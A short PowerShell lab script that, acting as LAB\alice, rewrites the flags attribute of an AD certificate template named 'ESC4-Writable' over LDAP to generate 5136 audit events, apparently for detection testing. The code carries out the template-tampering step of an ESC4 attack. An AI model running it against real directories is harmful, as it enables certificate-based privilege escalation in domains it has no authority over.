# h1-32-alice-flag-write.ps1 - write the template flags attribute as LAB\alice
# over LDAP (no AD module needed), to produce real 5136 events.
#   -Template ESC4-Writable -Flags 0x102BA
param([string]$Template = 'ESC4-Writable', [string]$Flags = '0x102BA')
$cfg = ([adsi]"LDAP://RootDSE").configurationNamingContext
$base = "CN=Certificate Templates,CN=Public Key Services,CN=Services,$cfg"
$de = [adsi]"LDAP://CN=$Template,$base"
"as=$([System.Security.Principal.WindowsIdentity]::GetCurrent().Name)"
"before_flags=$($de.Properties['flags'].Value)"
$de.Put('flags', [int]$Flags)
$de.SetInfo()
"wrote_flags=$Flags"
$de2 = [adsi]"LDAP://CN=$Template,$base"
"after_flags=$($de2.Properties['flags'].Value)"
'~DONE'
